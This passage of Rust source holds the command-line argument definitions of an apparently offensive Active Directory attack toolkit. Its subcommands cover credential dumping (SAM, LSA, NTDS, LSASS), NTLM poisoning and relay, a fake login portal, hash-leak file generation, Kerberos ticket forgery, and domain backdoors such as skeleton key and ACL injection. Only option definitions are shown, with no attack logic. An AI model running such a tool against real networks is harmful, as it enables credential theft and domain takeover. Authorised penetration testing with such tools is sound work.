        fake_spn: Option<String>,
        /// Remove the fake SPN after roasting
        #[arg(long, default_value_t = true)]
        cleanup: bool,
        /// Downgrade to RC4 for offline cracking
        #[arg(long, default_value_t = false)]
        downgrade_rc4: bool,
    },
    /// Rubeus-style kpasswd -- change or reset a Kerberos password
    Kpasswd {
        /// User to change password for (defaults to authenticated user)
        #[arg(short, long)]
        target_user: Option<String>,
        /// New password
        #[arg(short, long, required = true)]
        new_password: String,
        /// Reset another user's password (requires privileges)
        #[arg(long, default_value_t = false)]
        reset: bool,
    },
    /// Rubeus-style describe -- parse and describe a KIRBI/ccache ticket file
    Describe {
        /// Path to the ticket file
        #[arg(required = true)]
        file: String,
    },
}

// ----------------------------------------------------------
// Shadow Credential sub-commands
// ----------------------------------------------------------

#[derive(Subcommand, Clone)]
enum ShadowCredAction {
    /// Add a new KeyCredentialLink entry on the target object
    Add {
        /// Target DN or sAMAccountName
        #[arg(required = true)]
        target: String,
        /// Key size in bits (default: 2048)
        #[arg(long, default_value = "2048")]
        key_size: u16,
        /// Certificate validity in hours (default: 8760 = 1 year)
        #[arg(long, default_value = "8760")]
        validity_hours: u16,
    },
    /// List existing KeyCredentialLink entries on the target object
    List {
        /// Target DN or sAMAccountName
        #[arg(required = true)]
        target: String,
    },
    /// Remove a specific KeyCredentialLink entry by KeyId
    Remove {
        /// Target DN or sAMAccountName
        #[arg(required = true)]
        target: String,
        /// Key ID of the credential to remove (from `list` output)
        #[arg(long, required = true)]
        key_id: String,
    },
    /// Remove all KeyCredentialLink entries from the target object
    Clear {
        /// Target DN or sAMAccountName
        #[arg(required = true)]
        target: String,
        /// Skip confirmation prompt
        #[arg(long)]
        force: bool,
    },
}

// ----------------------------------------------------------
// dMSA/gMSA sub-commands
// ----------------------------------------------------------

#[derive(Subcommand, Clone)]
enum DmsaAction {
    /// BadSuccessor (CVE-2025-53779) -- dMSA delegation privilege escalation
    BadSuccessor {
        /// Target DC hostname or IP for LDAP
        #[arg(short, long, required = true)]
        target: String,
        /// Domain FQDN (e.g. corp.local)
        #[arg(short, long, required = true)]
        domain: String,
        /// sAMAccountName for the rogue dMSA
        #[arg(long, default_value = "RogueDmsa")]
        dmsa_name: String,
        /// Password for the rogue dMSA
        #[arg(long, default_value = "RogueDmsa123!")]
        dmsa_password: String,
        /// Target user DN for msDS-ManagedAccountPrecededByLink
        #[arg(long)]
        target_user_dn: Option<String>,
    },
    /// Golden dMSA/KDS -- extract KDS root key and derive gMSA/dMSA passwords
    Golden {
        /// Path to KDS root key file (binary dump of KDS root key from registry)
        #[arg(short, long)]
        kds_key_file: Option<String>,
        /// Domain FQDN for MSA enumeration via LDAP
        #[arg(short, long)]
        domain: Option<String>,
        /// DC hostname for LDAP connection
        #[arg(short = 'D', long)]
        target_dc: Option<String>,
        /// List only -- enumerate MSAs without deriving passwords
        #[arg(long, default_value_t = false)]
        list_only: bool,
        /// Output file for derived passwords (CSV)
        #[arg(short, long)]
        output: Option<String>,
    },
}

// ----------------------------------------------------------
// SMB sub-commands
// ----------------------------------------------------------

#[derive(Subcommand, Clone)]
enum SmbAction {
    /// List SMB shares with read/write access
    Shares {
        /// Target hostname or IP
        #[arg(short, long, required = true)]
        target: String,
    },
    /// Check admin access on remote hosts
    Admin {
        /// Comma-separated target hosts
        #[arg(short, long, required = true)]
        targets: String,
    },
    /// Recursively walk SMB shares and report every file (no default filter)
    Spider {
        /// Target hostname or IP
        #[arg(short, long, required = true)]
        target: String,
        /// Only report these extensions (comma-separated, e.g. .txt,.docx).
        /// Empty means no filtering -- every file is reported
        #[arg(short, long, default_value = "")]
        extensions: String,
        /// Only walk these shares (comma-separated, e.g. SYSVOL,NETLOGON).
        /// Default: every readable disk share the server advertises
        #[arg(short = 's', long)]
        share: Option<String>,
        /// Keyword to search inside file contents (case-insensitive)
        #[arg(long)]
        grep: Option<String>,
        /// Regex pattern to match inside file contents
        #[arg(long)]
        regex: Option<String>,
        /// Download matched files to this directory
        #[arg(long)]
        output_dir: Option<String>,
        /// Maximum recursion depth (default: 10)
        #[arg(long, default_value = "10")]
        max_depth: usize,
        /// Print every directory as it is entered, with its entry count
        #[arg(long)]
        show_dirs: bool,
    },
    /// Download a file from an SMB share
    Get {
        /// Target hostname or IP
        #[arg(short, long, required = true)]
        target: String,
        /// Remote file path: <share>/<path>, e.g. C$/Windows/Temp/file.txt
        #[arg(long, required = true)]
        path: String,
    },
    /// Upload a file to an SMB share (remote format: <share>/<path>, e.g. C$/Windows/Temp/file.txt)
    Put {
        /// Target hostname or IP
        #[arg(short, long, required = true)]
        target: String,
        /// Local file path
        #[arg(short, long, required = true)]
        local: String,
        /// Remote file path: <share>/<path>, e.g. C$/Windows/Temp/file.txt
        #[arg(short = 'r', long, required = true)]
        remote: String,
    },
    /// List directory contents on an SMB share
    Ls {
        /// Target hostname or IP
        #[arg(short, long, required = true)]
        target: String,
        /// Remote path: <share>/<path>, e.g. C$/Users or SYSVOL/LAINOSCP.local.
        /// A bare name (SYSVOL) is the share root
        #[arg(long, required = true)]
        path: String,
    },
    /// Delete a file on an SMB share
    Rm {
        /// Target hostname or IP
        #[arg(short, long, required = true)]
        target: String,
        /// Remote file path: <share>/<path>, e.g. C$/Windows/Temp/file.txt.
        /// A bare name (SYSVOL) is the share root
        #[arg(long, required = true)]
        path: String,
    },
    /// Create a directory on an SMB share
    Mkdir {
        /// Target hostname or IP
        #[arg(short, long, required = true)]
        target: String,
        /// Remote directory path: <share>/<path>, e.g. C$/Windows/Temp/newdir.
        /// A bare name (SYSVOL) is the share root
        #[arg(long, required = true)]
        path: String,
    },
    /// Interactive SMB shell (smbclient-compatible)
    ///
    /// Opens the shell directly on the share, exactly like
    /// `smbclient //host/share -U user%pass`. When `--share` is omitted the
    /// first readable data share is selected automatically (and printed).
    Shell {
        /// Target hostname or IP
        #[arg(short, long, required = true)]
        target: String,
        /// Share to open the shell on (default: first readable data share)
        #[arg(short = 's', long)]
        share: Option<String>,
        /// Initial remote directory inside the share
        #[arg(long)]
        path: Option<String>,
        /// Run a ';'-separated command script and exit (like `smbclient -c`)
        #[arg(short = 'c', long)]
        commands: Option<String>,
        /// Skip share enumeration output (used by scripts)
        #[arg(short = 'q', long)]
        quiet: bool,
    },
    /// Print the SMB signing key derivation inputs and outputs
    ///
    /// Dumps the NTLM exported session key, the cumulative pre-auth integrity
    /// hash and every candidate signing key, so they can be compared
    /// byte-for-byte against a capture of a known-good client (Impacket,
    /// NetExec, or Wireshark's SMB2 dissector). This is the diagnostic to run
    /// when a build such as Server 2022 (20348) rejects signatures.
    SignDiag {
        /// Target hostname or IP
        #[arg(short, long, required = true)]
        target: String,
    },
}

// ----------------------------------------------------------
// Dump source enum
// ----------------------------------------------------------

#[derive(Debug, Clone, Copy, clap::ValueEnum)]
enum DumpSource {
    /// Dump SAM hashes via remote registry hive extraction
    Sam,
    /// Dump LSA secrets (service accounts, DPAPI keys, machine account hash)
    Lsa,
    /// DRSUAPI DCSync -- pull all domain NTLM hashes via MS-DRSR replication
    #[value(alias = "dcsync")]
    Ntds,
    /// NTDS.dit via VSS+SMB @GMT shadow copy read (bypasses WS2025 file-write sandbox)
    NtdsVss,
    /// Dump DCC2 cached domain logon credentials
    Dcc2,
    /// Remote LSASS dump + download + parse (comsvcs.dll MiniDump on target, download .dmp, parse locally)
    Lsass,
}

#[derive(Debug, Clone, Copy, clap::ValueEnum)]
enum DumpLsassMethod {
    /// Auto-select: try MiniDump first, fall back to direct read
    Auto,
    /// In-process comsvcs.dll MiniDumpW (avoids rundll32.exe)
    MiniDump,
    /// Direct NtReadVirtualMemory page walk (no DLL loaded)
    Direct,
}

// ----------------------------------------------------------
// NTLM relay sub-commands
// ----------------------------------------------------------

#[derive(Subcommand, Clone)]
enum NtlmAction {
    /// LLMNR/NBT-NS/mDNS responder for credential capture
    Capture {
        /// Network interface to listen on
        #[arg(short, long, default_value = "eth0")]
        interface: String,
        /// Listener port
        #[arg(long, default_value = "0")]
        port: u16,
        /// Disable all poisoning (capture only mode)
        #[arg(long)]
        no_poison: bool,
        /// Enable mitm6 DHCPv6 poisoning
        #[arg(long)]
        mitm6: bool,
        /// Enable mDNS poisoning (default: disabled)
        #[arg(long)]
        mdns: bool,
        /// Enable LLMNR poisoning (default: enabled)
        #[arg(long, default_value_t = true)]
        llmnr: bool,
        /// Enable NBT-NS poisoning (default: enabled)
        #[arg(long, default_value_t = true)]
        nbtns: bool,
        /// Passive analysis mode -- log queries without poisoning
        #[arg(long)]
        analyze: bool,
        /// IP address to use in poisoned responses
        #[arg(long)]
        poison_ip: Option<String>,
        /// WPAD proxy URL (e.g., http://192.168.1.5:8080) or PAC script path
        #[arg(long)]
        wpad: Option<String>,
        /// SOCKS5 proxy for outbound connections (e.g. socks5://127.0.0.1:9050)
        #[arg(long)]
        socks5_proxy: Option<String>,
    },
    /// Generic NTLM relay to target
    Relay {
        /// Target hosts for relay
        #[arg(short, long, required = true, value_delimiter = ',')]
        targets: Vec<String>,
        /// Listener port
        #[arg(long, default_value = "0")]
        port: u16,
        /// Command to execute on targets (if SMB)
        #[arg(short, long)]
        command: Option<String>,
        /// Disable LLMNR/NBT-NS poisoning
        #[arg(long)]
        no_poison: bool,
        /// Enable mitm6 DHCPv6 poisoning
        #[arg(long)]
        mitm6: bool,
        /// Attempt LDAP signing bypass
        #[arg(long)]
        ldap_signing_bypass: bool,
        /// Hosts to coerce into authenticating (comma-separated)
        #[arg(long, value_delimiter = ',')]
        auto_coerce_targets: Vec<String>,
        /// Listener IP for coerced connections
        #[arg(long)]
        auto_coerce_listener: Option<String>,
        /// Domain for authenticated coercion triggers (default: null session)
        #[arg(long)]
        auto_coerce_domain: Option<String>,
        /// Username for authenticated coercion triggers
        #[arg(long)]
        auto_coerce_user: Option<String>,
        /// Password for authenticated coercion triggers
        #[arg(long)]
        auto_coerce_password: Option<String>,
        /// mTLS client certificate PEM file path
        #[arg(long)]
        tls_client_cert: Option<String>,
        /// mTLS client private key PEM file path
        #[arg(long)]
        tls_client_key: Option<String>,
        /// Validate TLS server certificates (non-relay/auditing mode)
        #[arg(long)]
        tls_verify: bool,
        /// SOCKS5 proxy address (host:port)
        #[arg(long)]
        socks5_proxy: Option<String>,
    },
    /// NTLM relay to MSSQL with a built-in SQL query workflow
    #[command(alias = "mssql-relay")]
    MssqlRelay {
        /// Target hosts for relay (mssql://host[:1433] or host[:port])
        #[arg(short, long, required = true, value_delimiter = ',')]
        targets: Vec<String>,
        /// Listener port
        #[arg(long, default_value = "0")]
        port: u16,
        /// SQL batch to execute on relayed sessions (default: SELECT @@VERSION)
        #[arg(short, long, default_value = "SELECT @@VERSION")]
        query: String,
        /// Disable LLMNR/NBT-NS poisoning
        #[arg(long)]
        no_poison: bool,
        /// SOCKS5 proxy address (host:port)
        #[arg(long)]
        socks5_proxy: Option<String>,
    },
    /// NTLM relay via SMB protocol
    SmbRelay {
        /// Target hosts for relay
        #[arg(short, long, required = true, value_delimiter = ',')]
        targets: Vec<String>,
        /// Listener port
        #[arg(long, default_value = "0")]
        port: u16,
        /// Command to execute on targets
        #[arg(short, long)]
        command: Option<String>,
        /// Enable mitm6 DHCPv6 poisoning
        #[arg(long)]
        mitm6: bool,
        /// Attempt LDAP signing bypass
        #[arg(long)]
        ldap_signing_bypass: bool,
        /// Hosts to coerce into authenticating (comma-separated)
        #[arg(long, value_delimiter = ',')]
        auto_coerce_targets: Vec<String>,
        /// Listener IP for coerced connections
        #[arg(long)]
        auto_coerce_listener: Option<String>,
        /// Domain for authenticated coercion triggers (default: null session)
        #[arg(long)]
        auto_coerce_domain: Option<String>,
        /// Username for authenticated coercion triggers
        #[arg(long)]
        auto_coerce_user: Option<String>,
        /// Password for authenticated coercion triggers
        #[arg(long)]
        auto_coerce_password: Option<String>,
        /// mTLS client certificate PEM file path
        #[arg(long)]
        tls_client_cert: Option<String>,
        /// mTLS client private key PEM file path
        #[arg(long)]
        tls_client_key: Option<String>,
        /// Validate TLS server certificates (non-relay/auditing mode)
        #[arg(long)]
        tls_verify: bool,
        /// SOCKS5 proxy address (host:port)
        #[arg(long)]
        socks5_proxy: Option<String>,
    },
    /// NTLM relay via HTTP protocol
    HttpRelay {
        /// Target hosts for relay
        #[arg(short, long, required = true, value_delimiter = ',')]
        targets: Vec<String>,
        /// Listener port
        #[arg(long, default_value = "0")]
        port: u16,
        /// Command to execute on targets
        #[arg(short, long)]
        command: Option<String>,
        /// Enable mitm6 DHCPv6 poisoning
        #[arg(long)]
        mitm6: bool,
        /// Attempt LDAP signing bypass
        #[arg(long)]
        ldap_signing_bypass: bool,
        /// Hosts to coerce into authenticating (comma-separated)
        #[arg(long, value_delimiter = ',')]
        auto_coerce_targets: Vec<String>,
        /// Listener IP for coerced connections
        #[arg(long)]
        auto_coerce_listener: Option<String>,
        /// Domain for authenticated coercion triggers (default: null session)
        #[arg(long)]
        auto_coerce_domain: Option<String>,
        /// Username for authenticated coercion triggers
        #[arg(long)]
        auto_coerce_user: Option<String>,
        /// Password for authenticated coercion triggers
        #[arg(long)]
        auto_coerce_password: Option<String>,
        /// mTLS client certificate PEM file path
        #[arg(long)]
        tls_client_cert: Option<String>,
        /// mTLS client private key PEM file path
        #[arg(long)]
        tls_client_key: Option<String>,
        /// Validate TLS server certificates (non-relay/auditing mode)
        #[arg(long)]
        tls_verify: bool,
        /// SOCKS5 proxy for outbound connections
        #[arg(long)]
        socks5_proxy: Option<String>,
    },
    /// Enhanced HTTP asymmetric relay -- full request capture and replay
    HttpAsymmetric {
        /// Target hosts for relay (e.g., smb://10.0.0.1:445, http://10.0.0.2:80)
        #[arg(short, long, required = true, value_delimiter = ',')]
        targets: Vec<String>,
        /// HTTP listener port
        #[arg(long, default_value = "80")]
        port: u16,
        /// Network interface to listen on
        #[arg(short, long, default_value = "0.0.0.0")]
        interface: String,
        /// SOCKS5 proxy for outbound connections
        #[arg(long)]
        socks5_proxy: Option<String>,
    },
    /// NTLM relay via LDAP with GSS-SPNEGO bypass
    LdapRelay {
        /// Target host IP
        #[arg(short, long, required = true)]
        target: String,
        /// Listener port
        #[arg(long, default_value = "389")]
        port: u16,
        /// Use LDAPS
        #[arg(long)]
        ldaps: bool,
        /// Disable LDAP signing bypass
        #[arg(long)]
        no_signing_bypass: bool,
        /// Hosts to coerce into authenticating (comma-separated)
        #[arg(long, value_delimiter = ',')]
        auto_coerce_targets: Vec<String>,
        /// Listener IP for coerced connections
        #[arg(long)]
        auto_coerce_listener: Option<String>,
        /// Domain for authenticated coercion triggers (default: null session)
        #[arg(long)]
        auto_coerce_domain: Option<String>,
        /// Username for authenticated coercion triggers
        #[arg(long)]
        auto_coerce_user: Option<String>,
        /// Password for authenticated coercion triggers
        #[arg(long)]
        auto_coerce_password: Option<String>,
        /// mTLS client certificate PEM file path
        #[arg(long)]
        tls_client_cert: Option<String>,
        /// mTLS client private key PEM file path
        #[arg(long)]
        tls_client_key: Option<String>,
        /// Validate TLS server certificates (non-relay/auditing mode)
        #[arg(long)]
        tls_verify: bool,
        /// SOCKS5 proxy for outbound connections
        #[arg(long)]
        socks5_proxy: Option<String>,
    },
    /// CVE-2026-70229: relay SMB NTLM auth into a signed LDAP session and
    /// inject a ModifyRequest in the same signed/sealed SASL record.
    #[command(alias = "ldap-reauth", alias = "ldap-signing-relay")]
    Switcheroo {
        /// LDAP target (ldap://host[:389] or ldaps://host[:636], or bare host)
        #[arg(short, long, required = true)]
        target: String,
        /// Network interface to listen on
        #[arg(short, long, default_value = "0.0.0.0")]
        interface: String,
        /// SMB listener port
        #[arg(long, default_value = "445")]
        port: u16,
        /// DN of the LDAP object to modify
        #[arg(long = "modify-dn")]
        modify_dn: String,
        /// Attribute to replace
        #[arg(long, default_value = "msDS-AllowedToActOnBehalfOfOtherIdentity")]
        attribute: String,
        /// UTF-8 value to write
        #[arg(long)]
        value: String,
        /// Hex-encoded binary value (overrides --value)
        #[arg(long = "value-hex")]
        value_hex: Option<String>,
        /// Only relay this victim (DOMAIN\\user)
        #[arg(long = "expected-victim")]
        expected_victim: Option<String>,
        /// Do not verify LDAPS server certificates
        #[arg(long = "insecure-ldap-tls")]
        insecure_ldap_tls: bool,
    },
    /// Standalone SMB daemon for credential capture or file serving
    #[command(alias = "smbd")]
    SmbDaemon {
        /// Network interface to listen on
        #[arg(short, long, default_value = "0.0.0.0")]
        interface: String,
        /// Listener port
        #[arg(long, default_value = "445")]
        port: u16,
        /// Custom NTLM challenge as 16-character hex string
        #[arg(long, value_parser = parse_hex_challenge)]
        challenge: Option<[u8; 8]>,
        /// Serve a local directory as an SMB file share (impacket
        /// smbserver.py parity) -- e.g. payload hosting for PrintNightmare.
        /// Credentials are still captured on every session setup.
        #[arg(long = "share-root")]
        share_root: Option<String>,
        /// Share name advertised over the wire (default: payloads)
        #[arg(long = "share-name", default_value = "payloads")]
        share_name: String,
        /// Output format for captured credentials
        #[arg(long = "hash-format", value_enum, default_value = "summary")]
        hash_format: SmbDaemonOutputFormat,
        /// Write captured hashes to file (appended)
        #[arg(short, long)]
        output_file: Option<String>,
        /// krbrelayx parity: advertise the Kerberos V5 SASL mech in session
        /// setup responses so Kerberos-aware clients hand over AP-REQ tickets
        /// instead of NTLM. Captured tickets are written as .kirbi files.
        #[arg(long = "krb5-capture")]
        krb5_capture: bool,
        /// Hex-encoded key (RC4 16B / AES128 16B / AES256 32B) used to decrypt
        /// captured AP-REQ tickets inline (e.g. the KRBTGT AES256 key from a
        /// DCSync, or a service account key from kerberoasting). When given,
        /// successful decrypts produce complete pass-the-ticket .kirbi files
        /// (session key + client principal embedded).
        #[arg(long = "krb-key")]
        krb_key: Option<String>,
        /// Directory to write captured .kirbi files into (default: .)
        #[arg(long = "ticket-dir", default_value = ".")]
        ticket_dir: String,
        /// krbrelayx --relay parity: forward every captured AP-REQ to this
        /// target and authenticate as the victim. URI form with scheme
        /// required: ldap://DC1:389, ldaps://DC1:636, http://WEB:80,
        /// https://WEB:443. Implies --krb5-capture.
        #[arg(long = "krb-relay")]
        krb_relay: Option<String>,
    },
    /// TLS-wrapped NTLM relay with optional mTLS client certificate verification
    TlsRelay {
        /// Target hosts for relay (e.g., smb://10.0.0.1:445, ldap://10.0.0.2:389)
        #[arg(short, long, required = true, value_delimiter = ',')]
        targets: Vec<String>,
        /// TLS listener port (typically 443 for HTTPS relay)
        #[arg(long, default_value = "443")]
        port: u16,
        /// Network interface to listen on
        #[arg(short, long, default_value = "0.0.0.0")]
        interface: String,
        /// PEM-encoded TLS certificate file path
        #[arg(long, required = true)]
        tls_cert: String,
        /// PEM-encoded TLS private key file path
        #[arg(long, required = true)]
        tls_key: String,
        /// PEM-encoded CA certificate for mTLS client verification (optional)
        #[arg(long)]
        mtls_client_ca: Option<String>,
        /// Channel binding token mode: "strip", "passthrough", or "validate"
        #[arg(long, default_value = "strip")]
        cbt_mode: String,
        /// SOCKS5 proxy for outbound relay connections
        #[arg(long)]
        socks5_proxy: Option<String>,
    },
    /// NTLM relay via Exchange (EWS/MAPI)
    Exchange {
        /// Target Exchange server
        #[arg(short, long, required = true)]
        target: String,
        /// Exchange listener port
        #[arg(long, default_value = "443")]
        port: u16,
        /// Disable TLS
        #[arg(long)]
        no_tls: bool,
        /// EWS path
        #[arg(long, default_value = "/EWS/Exchange.asmx")]
        ews_path: String,
        /// MAPI path
        #[arg(long, default_value = "/mapi/")]
        mapi_path: String,
        /// Prefer MAPI over EWS
        #[arg(long)]
        prefer_mapi: bool,
        /// Exchange version
        #[arg(long, default_value = "2019")]
        version: String,
        /// mTLS client certificate PEM file path
        #[arg(long)]
        tls_client_cert: Option<String>,
        /// mTLS client private key PEM file path
        #[arg(long)]
        tls_client_key: Option<String>,
        /// Validate TLS server certificates (non-relay/auditing mode)
        #[arg(long)]
        tls_verify: bool,
        /// SOCKS5 proxy for outbound connections (e.g. socks5://127.0.0.1:9050)
        #[arg(long)]
        socks5_proxy: Option<String>,
    },

    /// Captive portal -- serve fake login pages for form-based credential capture
    CaptivePortal {
        /// Port to serve the captive portal on
        #[arg(long, default_value = "8080")]
        port: u16,
        /// Network interface to listen on
        #[arg(short, long, default_value = "0.0.0.0")]
        interface: String,
        /// Portal template style (generic, office365, adfs)
        #[arg(long, default_value = "generic")]
        template: String,
        /// Company name displayed on the login page
        #[arg(long, default_value = "IT Department")]
        company: String,
        /// Target URL to redirect victims to after login
        #[arg(long)]
        redirect_url: Option<String>,
    },
    /// Generate hash-disclosure (NTLM leak) artifacts: CVE-2025-24054,
    /// CVE-2025-24071, CVE-2024-43451. Drop the generated files on a share /
    /// archive that the victim user is likely to interact with; Explorer
    /// authenticates to the attacker UNC path, leaking NTLMv2 hashes.
    Leak {
        /// Attacker UNC share (e.g. \\\\10.0.0.1\\leak)
        #[arg(long)]
        unc: String,
        /// Directory to write the artifacts into (default: current directory)
        #[arg(short, long)]
        output_dir: Option<String>,
        /// Only generate specific formats
        /// (library-ms, searchconnector-ms, url, website, scf, lnk)
        #[arg(short, long, value_delimiter = ',')]
        formats: Vec<String>,
        /// Print base64 of each file instead of writing to disk
        #[arg(long)]
        bundle: bool,
    },
}

// ----------------------------------------------------------
// Forge sub-commands
// ----------------------------------------------------------

#[derive(Subcommand, Clone)]
enum ForgeAction {
    /// Forge a Golden Ticket (krbtgt)
    Golden {
        /// Domain SID
        #[arg(long, required = true)]
        domain_sid: String,
        /// Username to impersonate
        #[arg(long, default_value = "Administrator")]
        user: String,
        /// RID of the user (default: 500 = Administrator)
        #[arg(long, default_value = "500")]
        rid: u32,
        /// krbtgt RC4 hash (32 hex chars)
        #[arg(long, required = true)]
        krbtgt_hash: String,
        /// Output file for the forged ticket
        #[arg(long, default_value = "golden.kirbi")]
        output: String,
    },
    /// Forge a Silver Ticket (service)
    Silver {
        /// Domain SID
        #[arg(long, required = true)]
        domain_sid: String,
        /// Username to impersonate
        #[arg(long, default_value = "Administrator")]
        user: String,
        /// RID of the user (default: 500 = Administrator)
        #[arg(long, default_value = "500")]
        rid: u32,
        /// Target SPN (e.g. cifs/dc01.corp.local)
        #[arg(long, required = true)]
        spn: String,
        /// Service RC4 hash (32 hex chars)
        #[arg(long, required = true)]
        service_hash: String,
        /// Output file for the forged ticket
        #[arg(long, default_value = "silver.kirbi")]
        output: String,
    },
    /// Forge a Diamond Ticket (modify legitimate TGT PAC)
    Diamond {
        /// Domain SID
        #[arg(long, required = true)]
        domain_sid: String,
        /// Username to impersonate
        #[arg(long, default_value = "Administrator")]
        user: String,
        /// RID of the user (default: 500 = Administrator)
        #[arg(long, default_value = "500")]
        rid: u32,
        /// krbtgt RC4 hash (32 hex chars)
        #[arg(long, required = true)]
        krbtgt_hash: String,
        /// krbtgt AES256 key (64 hex chars)
        #[arg(long)]
        krbtgt_aes256: Option<String>,
        /// Output file for the forged ticket
        #[arg(long, default_value = "diamond.kirbi")]
        output: String,
    },
    /// Forge a Sapphire Ticket (KDC-issued PAC bypass)
    Sapphire {
        /// Domain SID
        #[arg(long, required = true)]
        domain_sid: String,
        /// Username to impersonate
        #[arg(long, default_value = "Administrator")]
        user: String,
        /// Output file for the forged ticket
        #[arg(long, default_value = "sapphire.kirbi")]
        output: String,
    },
    /// Bronze Bit (CVE-2020-17049) -- S4U2Proxy forwardable flag bypass
    BronzeBit {
        /// Target SPN (e.g. cifs/dc01.corp.local)
        #[arg(long, required = true)]
        spn: String,
        /// Output file
        #[arg(long, default_value = "bronzebit.kirbi")]
        output: String,
    },
    /// Inter-realm TGT
    InterRealmTgt {
        /// Target domain FQDN
        #[arg(long, required = true)]
        target_domain: String,
        /// Domain SID
        #[arg(long, required = true)]
        domain_sid: String,
        /// krbtgt RC4 hash (32 hex chars)
        #[arg(long, required = true)]
        krbtgt_hash: String,
        /// Extra SIDs to inject (e.g. S-1-5-21-...-519 for Enterprise Admins)
        #[arg(long)]
        extra_sid: Option<String>,
        /// Output file
        #[arg(long, default_value = "interrealm.kirbi")]
        output: String,
    },
    /// Skeleton Key -- LSASS patching orchestration
    SkeletonKey {
        /// Path to payload binary (e.g. mimikatz.exe)
        #[arg(long)]
        payload_path: Option<String>,
        /// Master password for skeleton key
        #[arg(long, default_value = "overthrone")]
        master_password: String,
    },
    /// DSRM Backdoor -- sync DSRM password with domain account
    DsrmBackdoor {
        /// Domain SID
        #[arg(long, required = true)]
        domain_sid: String,
        /// krbtgt RC4 hash (32 hex chars)
        #[arg(long, required = true)]
        krbtgt_hash: String,
    },
    /// DCSync specific user
    DcSyncUser {
        /// User to DCSync
        #[arg(long, required = true)]
        user: String,
    },
    /// ACL Backdoor -- inject DCSync rights
    AclBackdoor {
        /// Target distinguished name
        #[arg(long, required = true)]
        target_dn: String,
        /// Trustee account
        #[arg(long, required = true)]
        trustee: String,
    },
    /// noPac (CVE-2021-42278 / CVE-2021-42287)
    NoPac {
        /// Target DC hostname
        #[arg(short, long, required = true)]
        target_dc: String,
    },
    /// Convert ticket format (kirbi/ccache/base64)
    ConvertTicket {
        /// Input file path
        #[arg(short, long, required = true)]
        input: String,
        /// Output format: kirbi, ccache, base64
        #[arg(short, long, required = true)]
        format: String,
    },
    /// Re-encrypt a ticket under a different krbtgt key (ticket rotation)
    RotateTicket {
        /// Input .kirbi file
        #[arg(short, long, required = true)]
        input: String,
        /// Old krbtgt key (hex, 16 bytes RC4 or 32 bytes AES256)
        #[arg(long, required = true)]
        old_key: String,
        /// New krbtgt key (hex, 16 bytes RC4 or 32 bytes AES256)
        #[arg(long, required = true)]
        new_key: String,
        /// Output .kirbi file
        #[arg(short, long, default_value = "rotated.kirbi")]
        output: String,
    },
    /// Convert a cracked AS-REP roast password into a usable TGT.
    /// If --hash is provided, the username and domain are auto-extracted from the hash.
    /// Ticket is saved to --output or auto-named in the current directory.
    AsRepToTgt {
        /// Cracked plaintext password from AS-REP roast
        #[arg(short, long, required = true)]
        cracked_password: String,
        /// Raw $krb5asrep$ hash -- auto-fills username/domain
        #[arg(long)]
        hash: Option<String>,
        /// Path to save the ticket (.kirbi)
        #[arg(short, long)]
        output: Option<String>,
    },
    /// Forge a TGT offline from cracked AS-REP password (no KDC contact)
    AsRepToTgtOffline {
        /// Cracked plaintext password from AS-REP roast
        #[arg(short, long, required = true)]
        cracked_password: String,
        /// Domain SID (S-1-5-21-...)
        #[arg(long, required = true)]
        domain_sid: String,
        /// User RID (default: 500)
        #[arg(long, default_value = "500")]
        user_rid: u32,
    },
    /// Interactive forge REPL - persistent ticket forging session
    Shell {
        /// Domain SID
        #[arg(long, required = true)]
        domain_sid: String,
        /// krbtgt hash (RC4 or AES256)
        #[arg(long, required = true)]
        krbtgt_hash: String,
        /// krbtgt AES256 key (optional, for Diamond tickets)
        #[arg(long)]
        krbtgt_aes256: Option<String>,
        /// Default username to impersonate
        #[arg(long, default_value = "Administrator")]
        user: String,
        /// Default RID to use
        #[arg(long, default_value = "500")]
        rid: u32,
    },
}

// ----------------------------------------------------------
// Lateral movement sub-commands
// ----------------------------------------------------------

#[derive(Subcommand, Clone)]
enum MoveAction {
    /// Enumerate domain trusts
    Trusts,
    /// Find cross-domain escalation paths
    Escalation,
    /// Analyze MSSQL linked server chains for lateral movement
    Mssql,
    /// Generate ASCII trust map
    Map,
}

// ----------------------------------------------------------
// BloodHound attack path analysis sub-commands
// ----------------------------------------------------------

#[derive(Subcommand, Clone)]
enum BloodHoundAction {
    /// Import SharpHound v2 JSON files from a directory into an attack graph
    Import {
        /// Directory containing BloodHound JSON files (*_users.json, *_computers.json, etc.)
        dir: String,
        /// Output file for the serialized attack graph (.json)
        #[arg(short, long)]
        output: Option<String>,
    },
    /// Find shortest attack path between two nodes
    Path {
        /// Source node (name@domain)
        from: String,
        /// Target node (name@domain)
        to: String,
        /// Path to a serialized attack graph JSON file
        #[arg(short, long)]
        graph: String,
    },
    /// Find all paths to Domain Admin from a starting node
    PathToDa {
        /// Source node (name@domain)
        from: String,
        /// Path to a serialized attack graph JSON file
        #[arg(short, long)]
        graph: String,
    },
    /// Show graph statistics
    Stats {
        /// Path to a serialized attack graph JSON file
        #[arg(short, long)]
        graph: String,
    },
    /// Find what targets are reachable from a starting node
    Reachable {
        /// Source node (name@domain)
        from: String,
        /// Path to a serialized attack graph JSON file
        #[arg(short, long)]
        graph: String,
    },
    /// List high-value targets ranked by graph centrality
    HighValue {
        /// Number of top targets to show
        #[arg(long, default_value = "10")]
        top: usize,
        /// Path to a serialized attack graph JSON file
        #[arg(short, long)]
        graph: String,
    },
    /// Run all pre-built BloodHound-style queries and produce a comprehensive analysis report
    Analyze {
        /// Path to a serialized attack graph JSON file
        #[arg(short, long)]
        graph: String,
        /// Target domain for DA path analysis
        #[arg(long, default_value = "corp.local")]
        domain: String,
        /// Max number of cheapest DA paths to include
        #[arg(long, default_value_t = 25)]
        limit: usize,
        /// Output file for JSON report (optional)
        #[arg(short, long)]
        output: Option<String>,
    },
    /// Collect BloodHound data via LDAP (SharpHound-equivalent)
    Collect {
        /// Collection methods: users, groups, computers, sessions, all (comma-separated)
        #[arg(short, long, default_value = "all")]
        collection: String,
        /// Output directory for JSON files
        #[arg(short, long, default_value = "./bloodhound")]
        output_dir: String,
        /// Compress output to a zip file
        #[arg(long, default_value_t = false)]
        zip: bool,
    },
}

// ----------------------------------------------------------
// Offline secrets dumping sub-commands
// ----------------------------------------------------------

#[derive(Subcommand, Clone)]
enum SecretsAction {
    /// Dump SAM hive
    Sam {
        /// Path to SAM registry hive
        #[arg(long, required = true)]
        sam: String,
        /// Path to SYSTEM registry hive
        #[arg(long, required = true)]
        system: String,
    },
    /// Dump LSA secrets
    Lsa {
        /// Path to SECURITY registry hive
        #[arg(long, required = true)]
        security: String,
        /// Path to SYSTEM registry hive
        #[arg(long, required = true)]
        system: String,
    },
